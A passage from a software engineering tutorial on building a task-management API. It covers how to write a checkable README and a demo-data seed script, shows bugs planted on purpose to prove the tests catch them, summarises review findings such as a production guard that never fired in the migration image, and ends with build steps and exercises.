The first screen ends with the tech stack, because that's the list a recruiter holds up
against a job description. Everything below it is for the engineer, who scrolls.

What makes an engineer believe it:

- **Claims you can check.** "Robust" and "production-ready" prove nothing, and a careful
  reader skips them. "Someone outside a workspace gets `404`" can be checked in two minutes
  with the demo data. Every highlight is that kind of sentence, and each design decision
  links to the chapter that explains it.
- **Show, don't tell.** A screenshot of `/docs`, one of a real request answered with the
  demo data, and a table that says what to try as each demo user: Carol gets the `403`, and
  Dave the `404`. Seeing the error you were promised is worth more than reading about it.
- **Every decision with its cost.** Keyset pagination can't jump to page N; an access token
  stays valid until it expires, even after a logout. A list of choices with only upsides
  reads like an advertisement. Naming the price shows the choice was weighed. In the same
  spirit, the roadmap ends with what isn't built yet: the gaps `SECURITY.md` already lists.
- **Numbers that stay true.** "Over 350 tests" will still be true after the next pull
  request, and an exact count wouldn't. The numbers that must be exact, the demo data's, are
  checked by a test.
- **Badges that check themselves.** The CI and CodeQL badges show the latest result on
  `main`, so they can't claim more than the last run.

The diagrams are text, too: Mermaid code blocks, which GitHub draws as diagrams.

```mermaid
flowchart LR
    token{"A valid access token?"} -->|no| e401["401: the body is never read"]
    token -->|yes| input{"Valid params, query and body?"}
```

A change to a diagram shows in a pull request as a text diff, and anyone can fix it with
a text editor; a picture would need the tool it was drawn with. GitHub shows a diagram with
a syntax error as an error box, so before committing, each one was parsed and drawn with
the Mermaid library.

The README is tested like code:

- `test/seed.test.ts` checks its demo section against `demo-data.ts` (Concept 7);
- CI runs its quick start as written, `docker compose up` then `run --rm seed`, and logs
  in as Alice;
- before committing, every request in "Try it" was sent to a running API with the demo data,
  and a script checked that every link in it leads to a file and a heading that exist.

It also leaves things out: adjectives, numbers nobody checks, and anything that isn't true
today. The reviews of earlier chapters kept finding sentences that "said a little more than
the truth". In a README, that's the most expensive mistake, because the engineer reading it
is checking exactly those sentences.

### Concept 9: The Power of Ten rules in this chapter

- **Rule 2 (every loop has a bound):** every loop of the seed goes over a fixed list in
  `demo-data.ts`: 4 users, 2 workspaces with their members and projects, 42 tasks. Nothing
  waits and nothing retries.
- **Rule 5 (assertions):** when it's done, the seed counts the users, workspaces, projects,
  tasks and pending invitations in the database, and checks that they're exactly what
  `demo-data.ts` describes. A seed that "succeeded" but left something out stops with
  `seeded {…}, expected {…}`.
- **Rule 7 (check every return value):** every request's status is checked (`post()`), and
  every answer the seed reads is parsed with Zod first (`Created`, `SignedUp`, `Invited`):
  it never takes an `id` or a token out of an answer it hasn't checked.
- **Rule 8 (no escape hatches):** no type assertion. `signUpEveryone()` collects the
  sessions in a `Partial<Sessions>`, and an invariant proves that all four are there.
  `as Sessions` would only have claimed it.
- **Rule 10 (zero warnings):** `prisma/` is linted and type-checked like `src/`, so the
  demo data must fit the API's own types: a task status the API doesn't know doesn't
  compile.

### How we know the tests work

As in chapters 5 and 6, each test was run against the bug it's meant to catch, put in
`seed.ts` on purpose, one at a time:

| Bug put in on purpose                                | Caught by                                                 |
| ---------------------------------------------------- | --------------------------------------------------------- |
| No check that the database is empty                  | the "already has users" test, and the command test        |
| No check for production                              | the production test                                       |
| Every task created by the project's creator          | the every-task test, and the "Carol may delete hers" test |
| Missing tables not explained                         | the "run the migrations first" test                       |
| Refused requests not noticed (only a `5xx` stops it) | the "stops at the first request" test                     |
| The pending invitation not sent                      | every test that seeds: the count at the end (Rule 5)      |
| Every member invited as `MEMBER`                     | every test that seeds: the API refused Bob's invitation   |
| The tasks created all at once, with `Promise.all()`  | the every-task test                                       |
| Due dates counted from a fixed day                   | the every-task test, and the due dates test               |
| Due dates all in the future (`Math.abs()`)           | the every-task test, and the due dates test               |
| Every task given the priority `MEDIUM`               | the every-task test (before the review, no test)          |
| Erin invited by the owner instead of Bob             | the pending invitation test                               |
| A wrong number in the summary                        | the command test                                          |
| How to start over with Docker left out               | the command test                                          |
| Any other error turned into a refusal                | the "any other error" test                                |

Two of these were caught by no test written for them. When the pending invitation is
missing, the count at the end of the seed doesn't match `demo-data.ts`, so every test that
seeds fails with `seeded {…, "pendingInvitations":0}, expected {…, "pendingInvitations":1}`:
the invariant is a test that runs every time the seed does, including on your machine. And
when Bob joins Acme as a member instead of an admin, the API itself refuses him the first
time he does what only an admin may do: inviting Erin gets `403 FORBIDDEN`, and the seed
stops there. That's the front door at work (Concept 2): a seed that wrote to the tables
directly would have loaded that wrong demo without a word.

The README test was checked the same way, with five changes to the README: Carol listed as
an admin, 40 tasks instead of 42, another password, 24 tasks in "Website relaunch", and 30
days for Erin's invitation. Each one makes it fail.

### What the review found

Before the pull request, two reviewers went through the step independently: one read the
code, the other checked every sentence of the docs against it. Each ran things rather than
only reading, and every finding was checked again before it was fixed:

| Found                                                | What could happen                                                                                                                                                                                                            | Fix                                                                                                                       |
| ---------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------- |
| The production guard couldn't fire where it mattered | The migration image carries the seed, and real deploys run that image, but it didn't set `NODE_ENV`: run there by mistake against a new production database, with no users yet, the seed would have loaded the demo accounts | The image says `NODE_ENV=production`; Compose and CI opt in with `development`, and CI checks that it refuses (Concept 3) |
| "To start over, run `npx prisma migrate reset`"      | The README's quick start needs only Docker: someone following it has no `npx`                                                                                                                                                | Both messages give both ways, locally and with Docker                                                                     |
| Erin's invitation expires                            | Seven days after the seed, Bob's step in the README shows an empty list                                                                                                                                                      | The README says so, and the seed counts pending invitations the API's way (`pending()`)                                   |
| "Over 350 tests run against PostgreSQL"              | Not all of them do: the unit tests of the permission table, of the lint rule and of `invariant()` need no database                                                                                                           | "Every test that needs a database uses a real PostgreSQL, never a mock"                                                   |
| "CI runs the README's Docker steps"                  | CI ran the same images with `docker run`, never Compose: a broken `docker-compose.yml` would have passed                                                                                                                     | A new job runs the README's commands as written (Concept 6)                                                               |

The reviews also found sentences that said a little more than the truth: the first
screen's "documents every route at `/docs`" read like the new `docs/` folder, which holds two
screenshots; "every rule in one file" (some rules, like who may delete a task, are in the
services); two "Cost" links that led to the wrong section; "it uses the documented routes and
nothing else" (it reads the database, to check that it's empty and to count); a comment that
said the tasks are listed in the file's order (the default list is newest first); and a
test named "overdue, soon, and none" that never checked a task due soon.

The tests got a review of their own afterwards, with the same question as in chapter 6: what
bug do they let through? They checked the counts, the order of one project's titles and the
stories, but not each task's fields, so a seed that gave every task the priority `MEDIUM`
passed all of them. Now one test compares every field of every task with `demo-data.ts`.

The first row is the lesson. The guard had a test, and the test passed:
`refusalFor({ NODE_ENV: 'production' })` refuses. But it tested the function, not the place
the function runs. The image that carries the seed never said it was production, so where
the guard mattered, it would never have fired. And Concept 3 said the second guard covered
for it, because "a real database always has users": not on its first day, which is exactly
when a deploy pipeline runs the migration image against it. Two guards that both fail in the
same situation are one guard. So now CI runs the seed from the image itself, with nothing
set, and fails unless it refuses: a guard is checked where it actually runs.

### Build it yourself

1. Write `demo-data.ts` first, as data only: two users, one workspace, one project, three
   tasks. Give the task fields the API's types (`CreateTaskBody['status']`), and try a
   status that doesn't exist.
2. Write `post()`: `app.inject()`, then a check of the status. Sign up one user and print
   what the API answers.
3. Create the workspace, invite the second user and accept as them. Then make the seed
   assign a task to someone who isn't a member, and read the API's answer.
4. Add the due dates with `dayAfter()`, with "today" passed in, and write the test that
   names the overdue tasks for a fixed day.
5. Add the two guards, tests first: seed twice, and watch the second run refuse.
6. Add the count at the end. Then skip one task in the seed's loop, and watch every test
   fail with `seeded {…}, expected {…}`.
7. Add the Compose job with `profiles: [demo]`. Run `docker compose up` and check that it
   doesn't start; then run `docker compose run --rm seed`.

### Exercises

1. **A demo with a history.** Every demo row is created "now", so every task was created in
   the same few seconds. Real data has weeks of history. What would it take to give the
   demo a past, and which of Concept 2's guarantees would you give up? Is there a way to
   keep the front door for everything else?
2. **A big demo, for performance.** Chapter 5's indexes matter at 100,000 tasks, not 42.
   Write a generator that makes 100,000 tasks from a fixed random seed. Why must the
   random numbers be the same on every run? About how long would 100,000 requests through
   `app.inject()` take, and what would you use instead?
3. **An idempotent seed.** Rewrite the seed to upsert every row by a unique key (the email,
   the workspace's name). What happens to a demo user who changed their password? To a task
   someone deleted? Decide, for each table, what "run it again" should mean.
4. **One command to start over.** Add `npm run db:demo`, which empties the database and
   seeds it again. It deletes everything, so: how does it make sure it never runs against
   a real database? (`NODE_ENV` is one answer; is the host in `DATABASE_URL` another?)
5. **A public demo.** If the API ran as a public demo, visitors would change and delete
   the demo data. Design a nightly reset. What happens to the people logged in at that
   moment, with an access token and a refresh token for users who no longer exist?
6. **Test the README's commands.** CI's `compose` job runs the README's Docker commands,
   but they're copied by hand into `ci.yml`: the two can drift. Write a job that takes the shell blocks out of
   `README.md` and runs them in a fresh runner. What do you do with a command that starts a
   server and never returns?
7. **The same README, another reader.** Rewrite the README's first screen for a product
   manager who will never run the API. What stays, what moves down, and what's missing? Then
   do it for a security reviewer.

### Words to know

seed data (reference, demo, test) · front door (seeding through the API) · guard ·
idempotent · upsert · invariant · deterministic data · passing the clock in · Compose
profile · one-off job · README · badge · trade-off · Mermaid diagram · docs as code
